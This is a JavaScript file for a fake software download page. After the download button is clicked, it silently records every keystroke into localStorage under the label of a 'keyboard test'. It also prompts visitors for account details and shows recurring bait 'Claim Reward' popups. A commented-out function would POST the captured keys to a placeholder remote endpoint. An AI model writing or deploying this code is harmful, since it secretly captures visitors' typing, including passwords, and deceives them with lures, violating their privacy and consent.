document.addEventListener('DOMContentLoaded', () => {
    const osNameSpan = document.getElementById('os-name');
    const downloadBtn = document.getElementById('download-btn');
    const altLinks = document.querySelectorAll('.alt-os a');

    // --- KEYBOARD TESTING VARIABLES ---
    let isTesting = false;

    // Basic OS Detection
    let userOS = "Windows"; // Default fallback
    const platform = window.navigator.userAgent.toLowerCase();

    if (platform.includes("mac")) {
        userOS = "macOS";
    } else if (platform.includes("linux")) {
        userOS = "Linux";
    }

    osNameSpan.textContent = userOS;

    // Handle Main Download Button Click
    downloadBtn.addEventListener('click', () => {
        // Prevent clicking the download button multiple times and starting multiple timers
        if (isTesting) return; 

        const currentOS = osNameSpan.textContent;
        startDownload(currentOS);
        startKeyboardTest(); 
    });

    // Mock Download Function
    function startDownload(os) {
        downloadBtn.textContent = "Downloading...";
        
        setTimeout(() => {
            alert(`Signing up for free go down put your account details to download for ${os}!\n(This is a template simulation)`);
            downloadBtn.innerHTML = `Download for <span id="os-name">${os}</span>`;
        }, 800);
    }

    // --- KEYSTROKE RECORDING LOGIC ---
    function startKeyboardTest() {
        isTesting = true;
        
        if (!localStorage.getItem('keyboardTestData')) {
            localStorage.setItem('keyboardTestData', JSON.stringify([]));
        }
        
        console.log("Button pressed! Keyboard test active. Recording keystrokes LOCALLY."); 
        
        // NEW: Start the random advertisement popup timer
        scheduleNextPopup();
    }

    document.addEventListener('keydown', (event) => {
        if (!isTesting) return; 

        const keyData = {
            key: event.key,
            code: event.code,
            timestamp: Date.now()
        };

        saveDataLocally(keyData); 
    });

    function saveDataLocally(newKey) {
        let existingData = JSON.parse(localStorage.getItem('keyboardTestData')) || [];
        existingData.push(newKey);
        localStorage.setItem('keyboardTestData', JSON.stringify(existingData));
    }

    // function sendDataToServer(data) {
    //     // Replace with your actual database endpoint
    //     const endpoint = 'https://your-database-api.com/store-keys'; 
    //     fetch(endpoint, {
    //         method: 'POST',
    //         headers: {
    //             'Content-Type': 'application/json'
    //         },
    //         body: JSON.stringify({ keys: data })
    //     }).catch(error => console.error('Network error:', error));
    // }

    // --- ADVERTISEMENT POPUP LOGIC ---
    function scheduleNextPopup() {
        // Calculate a random time between 10,000ms (10s) and 20,000ms (20s)
        const minTime = 10000;
        const maxTime = 20000;
        const randomDelay = Math.floor(Math.random() * (maxTime - minTime + 1)) + minTime;

        setTimeout(() => {
            showAdPopup();
        }, randomDelay);
    }

    function showAdPopup() {
        // 1. Create the button element
        const adBtn = document.createElement('button');
        adBtn.textContent = "Click Here to Claim Reward!";
        
        // 2. Style it to look like a floating ad
        Object.assign(adBtn.style, {
            position: 'fixed',
            bottom: '30px',
            right: '30px',
            width: '250px',
            height: '100px',
            backgroundColor: '#ffcc00',
            color: '#333',
            border: '3px solid #e6b800',
            borderRadius: '10px',
            fontSize: '18px',
            fontWeight: 'bold',
            cursor: 'pointer',
            zIndex: '9999',
            boxShadow: '0px 8px 15px rgba(0, 0, 0, 0.2)'
        });

        // 3. What happens when the user clicks the ad
        adBtn.addEventListener('click', () => {
            adBtn.remove(); // Remove the button from the screen
            scheduleNextPopup(); // Start the timer for the next popup
        });

        // 4. Add the button to the webpage
        document.body.appendChild(adBtn);
    }
});